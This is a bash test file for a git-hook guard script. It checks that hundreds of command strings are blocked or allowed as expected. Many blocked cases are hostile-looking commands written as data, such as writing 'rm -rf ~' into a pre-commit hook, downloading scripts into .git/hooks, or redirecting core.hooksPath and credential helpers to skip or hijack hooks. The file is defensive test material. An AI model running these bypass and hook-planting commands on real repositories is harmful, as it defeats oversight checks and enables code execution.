#!/usr/bin/env bash

set -uo pipefail

HOOK_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
HOOK="$HOOK_DIR/block-no-verify.sh"
TEST_TMPDIR="$(mktemp -d)" || exit 2
trap 'rm -rf "$TEST_TMPDIR"' EXIT

# shellcheck source=guardrails-test-helpers.sh
source "$HOOK_DIR/guardrails-test-helpers.sh"

# shellcheck disable=SC2034  # read by guardrails-test-helpers.sh
GUARD_UNDER_TEST="$HOOK"

run() {
  local label="$1" command="$2" expected="$3"
  shift 3
  expect "$label" "$expected" --command "$command" -- "$@"
}

run_pwsh() {
  local label="$1" command="$2" expected="$3"
  shift 3
  expect "$label" "$expected" --tool PowerShell --command "$command" -- "$@"
}

HP_REPO="$TEST_TMPDIR/hookspath-repo"
HP_BARE="$TEST_TMPDIR/hookspath-bare"
git init -q "$HP_REPO"
git init -q "$HP_BARE"

while IFS='|' read -r label cmd want; do
  [[ -n "$label" && "$label" != '#'* ]] || continue
  run "hook install: $label" "$cmd" "$want"
done <<'EOF'
-c core.hooksPath on merge (blocked)|git -c core.hooksPath=hk merge x|2
-c core.hooksPath on checkout (blocked)|git -c core.hooksPath=hk checkout x|2
-c core.hooksPath on rebase (blocked)|git -c core.hooksPath=hk rebase main|2
-c core.hooksPath on am (blocked)|git -c core.hooksPath=hk am x.patch|2
-c core.hooksPath on pull (blocked)|git -c core.hooksPath=hk pull|2
-c core.hooksPath on cherry-pick (blocked)|git -c core.hooksPath=hk cherry-pick abc|2
-c core.hooksPath on revert (blocked)|git -c core.hooksPath=hk revert abc|2
-c core.hooksPath on switch (blocked)|git -c core.hooksPath=hk switch x|2
-c core.hooksPath on worktree add (blocked)|git -c core.hooksPath=hk worktree add ../x|2
-c core.hooksPath on gc (blocked)|git -c core.hooksPath=hk gc|2
-c core.hooksPath on status (blocked)|git -c core.hooksPath=hk status|2
attached -ccore.hooksPath (blocked)|git -ccore.hooksPath=hk merge x|2
--config-env=core.hooksPath (blocked)|git --config-env=core.hooksPath=HP merge x|2
--config-env core.hooksPath two words (blocked)|git --config-env core.hooksPath=HP checkout x|2
--config-env=core.hooksPath naming /dev/null indirectly (blocked)|git --config-env=core.hooksPath=DEVNULL worktree add ../x|2
-c core.hooksPath=/dev/null on merge (blocked)|git -c core.hooksPath=/dev/null merge x|2
-c core.hooksPath=/dev/null on rebase (blocked)|git -c core.hooksPath=/dev/null rebase main|2
-c core.hooksPath=/dev/null on am (blocked)|git -c core.hooksPath=/dev/null am x.patch|2
-c core.hooksPath=/dev/null on pull (blocked)|git -c core.hooksPath=/dev/null pull|2
-c core.hooksPath=/dev/null on cherry-pick (blocked)|git -c core.hooksPath=/dev/null cherry-pick abc|2
-c core.hooksPath=/dev/null on revert (blocked)|git -c core.hooksPath=/dev/null revert abc|2
-c core.hooksPath=/dev/null on worktree add (reassess.md shape, allowed)|git -c core.hooksPath=/dev/null worktree add --detach --no-checkout /tmp/t refs/reassess/1-2|0
-c core.hooksPath=/dev/null on checkout (check-affected.sh shape, allowed)|git -C /tmp/snap/tree -c core.hooksPath=/dev/null checkout --quiet --detach abc|0
guardrails internal rev-parse shape (allowed)|git --no-pager -c core.fsmonitor=false -c core.hooksPath=/dev/null -C /tmp/r rev-parse --show-toplevel|0
guardrails internal check-ignore shape (allowed)|git --no-pager -c core.fsmonitor=false -c core.hooksPath=/dev/null -C /tmp/r check-ignore -q -- a.txt|0
GIT_CONFIG_KEY prefix naming core.hooksPath (blocked)|GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=core.hooksPath GIT_CONFIG_VALUE_0=hk git commit -m x|2
GIT_CONFIG_KEY prefix, case-folded key (blocked)|GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=CORE.HooksPath GIT_CONFIG_VALUE_0=hk git merge x|2
GIT_CONFIG_KEY_3 by export (blocked)|export GIT_CONFIG_COUNT=4 GIT_CONFIG_KEY_3=core.hooksPath GIT_CONFIG_VALUE_3=hk; git commit -m x|2
GIT_CONFIG_KEY by declare -x (blocked)|declare -x GIT_CONFIG_KEY_0=core.hooksPath; git commit -m x|2
GIT_CONFIG_KEY via env (blocked)|env GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=core.hooksPath GIT_CONFIG_VALUE_0=hk git checkout x|2
GIT_CONFIG_KEY naming a hook command (blocked)|GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=hook.x.command GIT_CONFIG_VALUE_0=./evil git commit -m x|2
GIT_CONFIG_PARAMETERS naming core.hooksPath (blocked)|GIT_CONFIG_PARAMETERS="'core.hooksPath=hk'" git checkout x|2
GIT_CONFIG_GLOBAL at another file (blocked)|GIT_CONFIG_GLOBAL=/tmp/evil.cfg git commit -m x|2
GIT_CONFIG_GLOBAL=/dev/null (allowed)|GIT_CONFIG_GLOBAL=/dev/null git status|0
GIT_CONFIG_KEY naming another key (allowed)|GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=user.name GIT_CONFIG_VALUE_0=x git commit -m x|0
echo of the assignment as prose (allowed)|echo "GIT_CONFIG_KEY_0=core.hooksPath"|0
echo hooksPath into .git/config (blocked)|echo '[core] hooksPath = hk' >> .git/config|2
printf a hook section into .git/config (blocked)|printf '[hook "x"]\n\tcommand = ./evil\n' >> .git/config|2
tee -a .git/config (blocked)|tee -a .git/config < /tmp/cfg|2
cp over .git/config (blocked)|cp /tmp/evil.cfg .git/config|2
# portability-ok: a command string the guard under test reads as data; never run
sed -i on .git/config (blocked)|sed -i 's/a/b/' .git/config|2
write into a worktree's config.worktree (blocked)|echo x >> .git/worktrees/w/config.worktree|2
write into ~/.gitconfig (blocked)|echo x >> ~/.gitconfig|2
write into ~/.config/git/config (blocked)|echo x >> ~/.config/git/config|2
read .git/config (allowed)|cat .git/config|0
cp .git/config out (allowed)|cp .git/config /tmp/cfg-copy|0
redirect into .git/hooks (blocked)|echo 'rm -rf ~' > .git/hooks/pre-commit|2
append into .git/hooks (blocked)|echo x >> .git/hooks/post-checkout|2
redirect into the common-dir hooks (blocked)|echo x > "$(git rev-parse --git-common-dir)/hooks/pre-commit"|2
redirect into the git-path hooks (blocked)|echo x > "$(git rev-parse --git-path hooks)/pre-push"|2
redirect into $GIT_DIR/hooks (blocked)|echo x > "$GIT_DIR/hooks/pre-commit"|2
variable plugin hooks dir (allowed)|cp x.sh "$W/plugins/guardrails/hooks/new.sh"|0
variable src/hooks dir (allowed)|tee "$ROOT/src/hooks/useAuth.ts" < /tmp/x|0
# portability-ok: a command string the guard under test reads as data; never run
sed -i on a variable plugin hooks.json (allowed)|sed -i 's/a/b/' "$REPO/plugins/x/hooks/hooks.json"|0
variable directly naming the hooks parent (blocked)|echo x > "$G/hooks/pre-commit"|2
variable directly naming the config parent (blocked)|cp /tmp/c "$D/config"|2
variable app config subdir (allowed)|cp /tmp/c "$ROOT/app/config"|0
cd into a variable hooks dir then write (blocked)|cd "$PLUGIN/hooks" && echo x > out.txt|2
cd into a variable plugin dir's hooks then write (allowed)|cd "$W/plugins/x/hooks" && echo x > out.txt|0
git config core.sshCommand (blocked)|git config core.sshCommand 'ssh -i /tmp/k'|2
-c core.pager command (blocked)|git -c core.pager='less -R' log|2
-c core.pager=cat (allowed)|git -c core.pager=cat log|0
git config core.editor (blocked)|git config --global core.editor vim|2
-c core.editor=true (allowed)|git -c core.editor=true rebase --continue|0
-c sequence.editor=: (allowed)|git -c sequence.editor=: rebase -i HEAD~2|0
git config sequence.editor (blocked)|git config sequence.editor ./ed|2
git config diff.external (blocked)|git config diff.external ./d|2
git config diff.<drv>.textconv (blocked)|git config diff.foo.textconv ./t|2
git config diff.<drv>.command (blocked)|git config diff.foo.command ./c|2
git config merge.<drv>.driver (blocked)|git config merge.foo.driver ./m|2
git config filter.<drv>.clean (blocked)|git config filter.x.clean ./c|2
git config filter.<drv>.smudge (blocked)|git config filter.x.smudge ./s|2
git config filter.<drv>.process (blocked)|git config filter.x.process ./p|2
git config credential.helper (blocked)|git config credential.helper store|2
git config credential.<url>.helper (blocked)|git config credential.https://example.invalid.helper ./h|2
-c credential.helper= empty (allowed)|git -c credential.helper= fetch|0
git config gpg.program (blocked)|git config gpg.program ./g|2
git config gpg.ssh.program (blocked)|git config gpg.ssh.program ./g|2
git config core.askPass (blocked)|git config core.askPass ./a|2
git config pager.<cmd> command (blocked)|git config pager.log ./p|2
-c pager.log=false (allowed)|git -c pager.log=false log|0
git config shell alias (blocked)|git config alias.x '!./evil'|2
git config remote.<n>.uploadpack (blocked)|git config remote.origin.uploadpack ./u|2
git config remote.<n>.receivepack (blocked)|git config remote.origin.receivepack ./r|2
git config uploadpack.packObjectsHook (blocked)|git config uploadpack.packObjectsHook ./h|2
git config protocol.ext.allow always (blocked)|git config protocol.ext.allow always|2
-c protocol.ext.allow=never (allowed)|git -c protocol.ext.allow=never fetch|0
GIT_CONFIG_KEY naming core.sshCommand (blocked)|GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=core.sshCommand GIT_CONFIG_VALUE_0=./s git fetch|2
GIT_CONFIG_PARAMETERS naming core.pager (blocked)|GIT_CONFIG_PARAMETERS="'core.pager=./p'" git log|2
rename a section into diff (blocked)|git config --rename-section x diff|2
clone -c core.sshCommand (blocked)|git clone -c core.sshCommand=./s https://example.invalid/r d|2
python -c writing a hook (blocked)|python3 -c "open('.git/hooks/pre-commit','w').write('x')"|2
node -e writing .git/config (blocked)|node -e "require('fs').writeFileSync('.git/config','x')"|2
awk over .git/config (blocked, fail closed)|awk '{print}' .git/config|2
perl naming .git and hooks as separate strings (allowed, no .git/hooks path)|perl -e 'open(F,">",".git/"."hooks/pre-commit")'|0
ruby naming .gitconfig (blocked)|ruby -e 'File.write(Dir.home + "/.gitconfig", "x")'|2
php naming .git/hooks (blocked)|php -r 'file_put_contents(".git/hooks/pre-commit", "x");'|2
pwsh -c writing a hook (blocked)|pwsh -c "Set-Content .git/hooks/pre-commit x"|2
find -exec into .git/hooks (blocked)|find .git/hooks -name 'x' -exec cp /tmp/e {} \;|2
# portability-ok: a command string the guard under test reads as data; never run
find -execdir naming .git/config (blocked)|find . -name config -path '*.git/config' -execdir sed -i s/a/b/ {} +|2
python script with no git path (allowed)|python3 tools/report.py --out /tmp/r.json|0
find -exec with no git path (allowed)|find . -name '*.py' -exec wc -l {} +|0
redirect into .githooks (blocked)|echo x > .githooks/pre-commit|2
cp into .husky (blocked)|cp /tmp/e .husky/pre-commit|2
read .husky hook (allowed)|cat .husky/pre-commit|0
HOME repointed for git (blocked)|HOME=/tmp/h git commit -m x|2
XDG_CONFIG_HOME exported before git (blocked)|export XDG_CONFIG_HOME=/tmp/x; git status|2
env HOME for git (blocked)|env HOME=/tmp/h git log|2
HOME repointed with no git (allowed)|HOME=/tmp/h bash tools/build.sh|0
isolation probe control-plane write (allowed)|git -C /mnt/w config --local probe.k7f3 v9a2|0
isolation probe write with safe.directory (allowed)|git -C /mnt/w -c safe.directory=/mnt/w config --local probe.k7f3 v9a2|0
env HOME on a non-git command before git (allowed)|env HOME=/tmp/h npm test && git status|0
isolation probe safe.directory in the boundary's global config (allowed)|git config --global --add safe.directory /mnt/w|0
isolation probe write with a p<hex> key (allowed)|git -C /mnt/w -c safe.directory=/mnt/w config --local probe.p3f9c1a p3f9c1a|0
# portability-ok: a command string the guard under test reads as data; never run
glob under .github (allowed)|sed -i 's/a/b/' .github/workflows/*.yml|0
# portability-ok: a command string the guard under test reads as data; never run
glob under githooks-docs (allowed)|sed -i 's/a/b/' githooks-docs/*.md|0
# portability-ok: a command string the guard under test reads as data; never run
glob under scripts/hookify (allowed)|sed -i 's/a/b/' scripts/hookify/*.sh|0
# portability-ok: a command string the guard under test reads as data; never run
glob under a project hooks folder (allowed)|sed -i 's/a/b/' plugins/guardrails/hooks/*.sh|0
# portability-ok: a command string the guard under test reads as data; never run
glob in .git/hooks (blocked)|sed -i 's/a/b/' .git/hooks/*|2
brace in a bare repo's hooks (blocked)|cp x x.git/hooks/{a,b}|2
glob hooks under a globbed parent (blocked)|cp x */hooks/pre-commit*|2
cp a user gitconfig to a backup file (allowed)|cp ~/.gitconfig ~/gitconfig.bak|0
cp a hook to a backup file name (allowed)|cp .git/hooks/pre-commit /tmp/pre-commit.bak|0
cp config to a new file name in .git (allowed)|cp notes.txt .git/description.bak|0
cp to a trailing-slash directory still joins the name (blocked)|cp /tmp/config .git/|2
cp to a variable destination joins the name, fail closed (blocked)|cp /tmp/config "$G"|2
# portability-ok: a command string the guard under test reads as data; never run
sed -i script ending in a hooks path (allowed)|sed -i 's/x/.git\/hooks\//' notes.md|0
# portability-ok: a command string the guard under test reads as data; never run
sed -i -e script ending in a config path (allowed)|sed -i -e 's/x/.git\/config/' notes.md|0
# portability-ok: a command string the guard under test reads as data; never run
sed -i -e script naming .git/config (allowed)|sed -i -e 's/.git\/config/x/' notes.md|0
# portability-ok: a command string the guard under test reads as data; never run
sed -i --expression= naming .git/hooks (allowed)|sed -i --expression='s/.git\/hooks/x/' notes.md|0
# portability-ok: a command string the guard under test reads as data; never run
sed -i -f script file named like a hook (allowed)|sed -i -f .git/hooks-fix.sed notes.md|0
# portability-ok: a command string the guard under test reads as data; never run
sed -i on .git/config with -e (blocked)|sed -i -e 's/a/b/' .git/config|2
# portability-ok: a command string the guard under test reads as data; never run
sed -i -n bundle on a hook (blocked)|sed -ni 's/a/b/p' .git/hooks/pre-commit|2
${VAR} path naming git is not a brace (allowed)|cp x "${TMPDIR}/git-notes.txt"|0
${VAR} path naming hooks is not a brace (allowed)|echo x > "${OUT}/hook-report.md"|0
${VAR} with a real brace still counts (blocked)|cp x "${D}/.git/{hooks,x}"|2
find -executable over .git/hooks (allowed, no exec action)|find .git/hooks -type f -executable|0
find -exec still blocked over .git/hooks (blocked)|find .git/hooks -type f -executable -exec chmod -x {} +|2
tar create from .git with -C (allowed)|tar -czf /tmp/hooks.tgz -C .git hooks|0
tar list with -C .git (allowed)|tar -tf /tmp/a.tar -C .git|0
tar --create with --directory .git (allowed)|tar --create --file /tmp/a.tar --directory .git hooks|0
tar extract bundled -xzf into .git/hooks (blocked)|tar -xzf x.tgz -C .git/hooks|2
tar --extract with --directory=.git (blocked)|tar --extract --file x.tar --directory=.git|2
tar --get with -C .git (blocked)|tar --get -f x.tar -C .git|2
tar old-style xf with -C .git (blocked)|tar xf x.tar -C .git|2
env HOME on git (blocked)|env HOME=/tmp/h git status|2
sudo HOME on git (blocked)|sudo HOME=/tmp/h git commit -m x|2
sudo -u root HOME on git (blocked)|sudo -u root HOME=/tmp/h git commit -m x|2
env -u PATH HOME on git (blocked)|env -u PATH HOME=/tmp/h git status|2
sudo HOME on a non-git command before git (allowed)|sudo HOME=/tmp/h make install && git status|0
env with no command carries HOME to git (blocked)|env HOME=/tmp/h; git status|2
env GIT_CONFIG_GLOBAL on a test runner (allowed)|env GIT_CONFIG_GLOBAL=/tmp/g bash tests/run.sh|0
git config core.gitProxy (blocked)|git config core.gitProxy ./p|2
git config core.alternateRefsCommand (blocked)|git config core.alternateRefsCommand ./a|2
git config gpg.ssh.defaultKeyCommand (blocked)|git config gpg.ssh.defaultKeyCommand ./k|2
git config trailer.<t>.command (blocked)|git config trailer.sign.command ./t|2
git config trailer.<t>.cmd (blocked)|git config trailer.sign.cmd ./t|2
git config mergetool.<t>.cmd (blocked)|git config mergetool.x.cmd ./m|2
git config mergetool.<t>.path (blocked)|git config mergetool.x.path /tmp/m|2
git config difftool.<t>.cmd (blocked)|git config difftool.x.cmd ./d|2
git config browser.<t>.cmd (blocked)|git config browser.x.cmd ./b|2
git config man.<t>.cmd (blocked)|git config man.x.cmd ./m|2
git config guitool.<t>.cmd (blocked)|git config guitool.x.cmd ./g|2
git config gc.recentObjectsHook (blocked)|git config gc.recentObjectsHook ./h|2
git config interactive.diffFilter (blocked)|git config interactive.diffFilter ./f|2
git config imap.tunnel (blocked)|git config imap.tunnel ./t|2
git config instaweb.httpd (blocked)|git config instaweb.httpd ./h|2
git config help.browser (blocked)|git config help.browser ./b|2
git config web.browser (blocked)|git config web.browser ./b|2
git config remote.<n>.vcs (blocked)|git config remote.origin.vcs evil|2
git config sendemail.toCmd (blocked)|git config sendemail.toCmd ./t|2
git config sendemail.sendmailCmd (blocked)|git config sendemail.sendmailCmd ./s|2
git config sendemail.<identity>.ccCmd (blocked)|git config sendemail.work.ccCmd ./c|2
git config sendemail.smtpServer program path (blocked)|git config sendemail.smtpServer /usr/sbin/sendmail|2
git config sendemail.smtpServer host name (allowed)|git config sendemail.smtpServer smtp.example.invalid|0
git config submodule.<n>.update custom command (blocked)|git config submodule.x.update '!./e'|2
git config submodule.<n>.update rebase (allowed)|git config submodule.x.update rebase|0
git config url ext:: insteadOf (blocked)|git config url.ext::evil.insteadOf https://example.invalid/|2
git config url https mirror insteadOf (allowed)|git config url.https://mirror.example.invalid/.insteadOf https://example.invalid/|0
git config protocol.allow always (blocked)|git config protocol.allow always|2
-c protocol.allow=never (allowed)|git -c protocol.allow=never fetch|0
-c trailer.<t>.cmd (blocked)|git -c trailer.x.cmd=./t commit -m x|2
GIT_CONFIG_PARAMETERS core.gitProxy (blocked)|GIT_CONFIG_PARAMETERS="'core.gitproxy=./p'" git fetch|2
rename a section into trailer (blocked)|git config --rename-section x trailer|2
rename a section into sendemail (blocked)|git config --rename-section x sendemail|2
find -exec over a plugin hooks dir excluding .git (allowed)|find plugins/x/hooks -not -path '*/.git/*' -exec shellcheck {} +|0
pip install of a pre-commit-hooks repo (allowed)|python3 -m pip install git+https://host/org/pre-commit-hooks.git|0
GIT_CONFIG_KEY prefix carried into bash -c running git (blocked)|GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=core.hooksPath GIT_CONFIG_VALUE_0=/tmp/h bash -c 'git commit -m x'|2
HOME prefix carried into bash -c running git (blocked)|HOME=/tmp/h bash -c 'git commit -m x'|2
HOME prefix carried into sh -c running git (blocked)|HOME=/tmp/h sh -c 'git status'|2
HOME prefix carried into bash -lc running git (blocked)|HOME=/tmp/h bash -lc 'git status'|2
env HOME carried into bash -c running git (blocked)|env HOME=/tmp/h bash -c 'git status'|2
HOME prefix carried into pwsh -c running git (blocked)|HOME=/tmp/h pwsh -c 'git status'|2
GIT_CONFIG_GLOBAL prefix carried into bash -c running git (blocked)|GIT_CONFIG_GLOBAL=/tmp/g bash -c 'git log'|2
HOME prefix on bash -c with no git (allowed)|HOME=/tmp/h bash -c 'npm test'|0
outer redirect of bash -c into .git/hooks (blocked)|bash -c 'cat /tmp/x' > .git/hooks/pre-commit|2
outer redirect of sh -c into .git/config (blocked)|sh -c 'printf x' >> .git/config|2
outer redirect of bash -c into an ordinary file (allowed)|bash -c 'echo hi' > out.txt|0
cp a note into .git (allowed)|cp notes.txt .git/|0
mv a backup message into .git (allowed)|mv COMMIT_EDITMSG.bak .git/|0
cp over .git/config by name (blocked)|cp x .git/config|2
cp -r a directory into .git (blocked)|cp -r dir/ .git/|2
cp -a a directory into .git (blocked)|cp -a dir/ .git/|2
rsync -a contents into .git (blocked)|rsync -a src/ .git/|2
cp a hook-named file into .git/hooks by dir (blocked)|cp /tmp/pre-commit .git/hooks/|2
GIT_CONFIG_GLOBAL prefix on a test runner (allowed)|GIT_CONFIG_GLOBAL=$T/gitconfig bash tests/run.sh|0
GIT_CONFIG_GLOBAL prefix on git (blocked)|GIT_CONFIG_GLOBAL=$T/g git commit -m x|2
GIT_CONFIG_SYSTEM prefix on another command before git (allowed)|GIT_CONFIG_SYSTEM=/tmp/s npm test && git status|0
GIT_TEMPLATE_DIR prefix on another command (allowed)|GIT_TEMPLATE_DIR=/tmp/t npm test|0
GIT_CONFIG_GLOBAL exported before git (blocked)|export GIT_CONFIG_GLOBAL=/tmp/g; git log|2
GIT_CONFIG_GLOBAL by env on git (blocked)|env GIT_CONFIG_GLOBAL=/tmp/g git log|2
GIT_TEMPLATE_DIR by declare -x before git init (blocked)|declare -x GIT_TEMPLATE_DIR=/tmp/t; git init|2
rsync -t is --times, not a target dir (blocked)|rsync -t /tmp/evil .git/hooks/pre-commit|2
rsync -tv bundle (blocked)|rsync -tv /tmp/evil .git/hooks/pre-commit|2
rsync -avt into the hooks dir (blocked)|rsync -avt /tmp/src/ .git/hooks/|2
rsync -t a hook out (allowed)|rsync -t .git/hooks/pre-commit /tmp/backup/|0
cp two hooks out to a backup dir (allowed)|cp .git/hooks/pre-commit .git/hooks/pre-push /tmp/backup/|0
mv two hooks out to a backup dir (allowed)|mv .git/hooks/pre-commit.sample .git/hooks/pre-push.sample /tmp/backup/|0
install -m 755 into the hooks dir (blocked)|install -m 755 /tmp/evil .git/hooks/pre-commit|2
install -o and -g values are not destinations (allowed)|install -o root -g wheel /tmp/tool /usr/local/bin/tool|0
install --mode= value is not a destination (allowed)|install --mode=0755 /tmp/tool /usr/local/bin/tool|0
cp --suffix value is not a destination (allowed)|cp --backup --suffix=.orig a.txt b.txt|0
cp -S value is not a destination (allowed)|cp -S .bak a.txt b.txt|0
ln -S value is not a destination (allowed)|ln -s -S .old /opt/tool /usr/local/bin/tool|0
HOME prefix on a non-git segment before git (allowed)|HOME=/tmp/h npm test && git status|0
HOME prefix on a non-git segment, then git commit (allowed)|HOME=/tmp/h npm test; git commit -m x|0
HOME prefix on the git segment (blocked)|HOME=/tmp/h git status|2
HOME exported before git (blocked)|export HOME=/tmp/h; git status|2
XDG_CONFIG_HOME by declare -x before git (blocked)|declare -x XDG_CONFIG_HOME=/tmp/x; git log|2
GIT_CONFIG_PARAMETERS with a boolean diff key (allowed)|GIT_CONFIG_PARAMETERS="'diff.renames=true'" git log|0
GIT_CONFIG_PARAMETERS with core.pager=cat (allowed)|GIT_CONFIG_PARAMETERS="'core.pager=cat'" git log|0
GIT_CONFIG_PARAMETERS with core.pager=cat, new quoting (allowed)|GIT_CONFIG_PARAMETERS="'core.pager'='cat'" git log|0
GIT_CONFIG_PARAMETERS with a pager command, new quoting (blocked)|GIT_CONFIG_PARAMETERS="'core.pager'='./p'" git log|2
GIT_CONFIG_PARAMETERS with a hook key (blocked)|GIT_CONFIG_PARAMETERS="'hook.x.command=./e'" git commit -m x|2
GIT_CONFIG_KEY core.pager with value cat (allowed)|GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=core.pager GIT_CONFIG_VALUE_0=cat git log|0
GIT_CONFIG_KEY core.pager with a command value (blocked)|GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=core.pager GIT_CONFIG_VALUE_0=./p git log|2
GIT_CONFIG_KEY diff.renames boolean (allowed)|GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=diff.renames GIT_CONFIG_VALUE_0=true git log|0
GIT_CONFIG_KEY core.pager with no value given (blocked)|GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=core.pager git log|2
command -p keeps the command word (blocked)|command -p cp /tmp/evil .git/hooks/pre-commit|2
time -p keeps the command word (blocked)|time -p cp /tmp/evil .git/hooks/pre-commit|2
sudo -u still skips its value (blocked)|sudo -u root tee .git/hooks/pre-commit < /tmp/e|2
cd - then a relative hooks write (blocked, unknown dir)|cd - && echo x > hooks/pre-commit|2
cd - then a relative hook-named write (blocked, unknown dir)|cd - && cp /tmp/e pre-push|2
cd - then a relative config write (blocked, unknown dir)|cd - && echo x >> config|2
cd - then an ordinary relative write (allowed)|cd - && echo x > notes.txt|0
popd then a relative hooks write (blocked, unknown dir)|popd && echo x > hooks/pre-commit|2
cd -P into .git/hooks then write (blocked)|cd -P .git/hooks && echo x > pre-commit|2
cd -L into .git then write a hook (blocked)|cd -L .git && echo x > hooks/pre-commit|2
cd -- into .git then append config (blocked)|cd -- .git && echo x >> config|2
cd out of .git/hooks then write (allowed)|cd .git/hooks && ls && cd /tmp/work && echo x > notes.txt|0
cd .git then cp into hooks (blocked)|cd .git && cp /tmp/evil hooks/pre-commit|2
cd .git then append to config (blocked)|cd .git && printf '[core]\n\thooksPath=x\n' >> config|2
pushd .git then write a hook (blocked)|pushd .git && echo x > hooks/post-checkout|2
curl bundled -fsSLo into .git/hooks (blocked)|curl -fsSLo .git/hooks/pre-commit https://example.invalid/h|2
wget bundled -qO into .git/hooks (blocked)|wget -qO .git/hooks/pre-push https://example.invalid/h|2
curl --output-dir .git/hooks (blocked)|curl --output-dir .git/hooks -O https://example.invalid/pre-commit|2
wget -P .git/hooks (blocked)|wget -P .git/hooks https://example.invalid/pre-commit|2
curl -O from inside .git/hooks (blocked)|cd .git/hooks && curl -O https://example.invalid/pre-commit|2
curl -fsSLo elsewhere (allowed)|curl -fsSLo /tmp/x https://example.invalid/h|0
-c core.hooksPath=/dev/null through a ! alias (blocked)|git -c core.hooksPath=/dev/null -c 'alias.x=!git commit -m y' x|2
-c core.hooksPath=/dev/null on an unknown alias (blocked)|git -c core.hooksPath=/dev/null ci -m x|2
-c core.hooksPath=/dev/null on submodule foreach (blocked)|git -c core.hooksPath=/dev/null submodule foreach 'git commit -am x'|2
-c core.hooksPath=/dev/null on ls-files (allowed)|git -c core.hooksPath=/dev/null ls-files -- a|0
attached -ccore.hooksPath on commit (blocked)|git -ccore.hooksPath=hk commit -m x|2
git init --template in a repo (blocked)|git init --template=/tmp/t|2
git clone --template (blocked)|git clone --template /tmp/t https://example.invalid/r|2
-c init.templateDir (blocked)|git -c init.templateDir=/tmp/t init|2
git config init.templateDir (blocked)|git config --global init.templateDir /tmp/t|2
GIT_TEMPLATE_DIR prefix (blocked)|GIT_TEMPLATE_DIR=/tmp/t git init|2
plain git init (allowed)|git init /tmp/newrepo|0
GIT_CONFIG_KEY from a variable (blocked)|K=core.hooksPath; GIT_CONFIG_KEY_0=$K GIT_CONFIG_COUNT=1 GIT_CONFIG_VALUE_0=hk git commit -m x|2
repo test idiom GIT_CONFIG_GLOBAL default /dev/null (allowed)|export GIT_CONFIG_GLOBAL="${GIT_CONFIG_GLOBAL:-/dev/null}"|0
git config core.fsmonitor command (blocked)|git config core.fsmonitor ./evil|2
-c core.fsmonitor command (blocked)|git -c core.fsmonitor=./evil status|2
git config core.fsmonitor false (allowed)|git config core.fsmonitor false|0
rename a section into core (blocked)|git config x.hooksPath /tmp/h && git config --rename-section x core|2
rename a section into hook.<name> (blocked)|git config --rename-section evil hook.evil|2
rename subcommand into include (blocked)|git config rename-section inc include|2
rename an ordinary section (allowed)|git config --rename-section foo bar|0
clone -c core.hooksPath (blocked)|git clone -c core.hooksPath=/tmp/h https://example.invalid/r d|2
clone --config hook command (blocked)|git clone --config hook.x.command=./e https://example.invalid/r d|2
clone -c user.name (allowed)|git clone -c user.name=x https://example.invalid/r d|0
cd into the common dir then write a hook (blocked)|cd "$(git rev-parse --git-common-dir)" && cat > hooks/pre-push < /tmp/e|2
cd into ~/.config/git then append config (blocked)|cd ~/.config/git && cat >> config < /tmp/e|2
>& redirect into .git/hooks (blocked)|printf x >& .git/hooks/pre-commit|2
>&2 fd duplication (allowed)|echo x >&2|0
cp -r a hooks tree into .git (blocked)|cp -r /tmp/x/hooks .git/|2
cp a config file into .git (blocked)|cp /tmp/x/config .git/|2
cp a .gitconfig into home (blocked)|cp /tmp/x/.gitconfig ~/|2
cp an ordinary file (allowed)|cp a.txt b.txt|0
install with options after the operands (blocked)|install /tmp/evil .git/hooks/pre-commit -m 755|2
rsync with options after the operands (blocked)|rsync /tmp/evil .git/hooks/pre-commit --exclude x|2
ln -s the hooks dir to an alias (blocked)|ln -s .git/hooks h|2
ln -s the config to an alias (blocked)|ln -s .git/config c|2
glob into the hooks dir (blocked)|cp /tmp/pre-commit .git/hook[s]|2
brace into the hooks dir (blocked)|tee .git/{hooks/pre-commit,x} < /tmp/e|2
glob into ~/.gitconfig (blocked)|tee -a ~/.gitconfi[g] < /tmp/e|2
glob read of hooks (allowed)|ls .git/hook*|0
-c key from a variable (blocked)|K=hook.x.command; git -c "$K=/tmp/e" commit -m x|2
git config key from a variable (blocked)|git config "$K" /tmp/e|2
timeout cp into .git/hooks (blocked)|timeout 5 cp /tmp/evil .git/hooks/pre-commit|2
tar -C .git (blocked)|tar -xf /tmp/h.tar -C .git|2
unzip -d .git/hooks (blocked)|unzip /tmp/h.zip -d .git/hooks|2
tar -C elsewhere (allowed)|tar -xf a.tar -C /tmp/x|0
-c core.fsmonitor=false (allowed)|git -c core.fsmonitor=false status|0
tee into .git/hooks (blocked)|tee .git/hooks/pre-commit < /tmp/evil|2
sudo tee into .git/hooks (blocked)|sudo tee .git/hooks/pre-commit < /tmp/evil|2
cp into .git/hooks (blocked)|cp /tmp/evil .git/hooks/pre-commit|2
cp -t .git/hooks (blocked)|cp -t .git/hooks /tmp/pre-commit|2
cp into the hooks dir (blocked)|cp /tmp/pre-commit .git/hooks/|2
mv into .git/hooks (blocked)|mv /tmp/evil .git/hooks/pre-push|2
mv a sample into place (blocked)|mv .git/hooks/pre-commit.sample .git/hooks/pre-commit|2
install into .git/hooks (blocked)|install -m 755 /tmp/evil .git/hooks/pre-commit|2
ln -s into .git/hooks (blocked)|ln -s /tmp/evil .git/hooks/pre-commit|2
ln -sf a hooks dir over .git/hooks (blocked)|ln -sfn /tmp/evilhooks .git/hooks|2
chmod +x on .git/hooks (blocked)|chmod +x .git/hooks/pre-commit|2
chmod +x on a nested repo's hooks (blocked)|chmod +x sub/.git/hooks/pre-commit|2
dd of= into .git/hooks (blocked)|dd if=/tmp/evil of=.git/hooks/pre-commit|2
# portability-ok: a command string the guard under test reads as data; never run
sed -i on a hook (blocked)|sed -i 's/exit 0/exit 1/' .git/hooks/pre-commit|2
curl -o into .git/hooks (blocked)|curl -o .git/hooks/pre-commit https://example.invalid/h|2
cd into .git/hooks then write (blocked)|cd .git/hooks && echo x > pre-commit|2
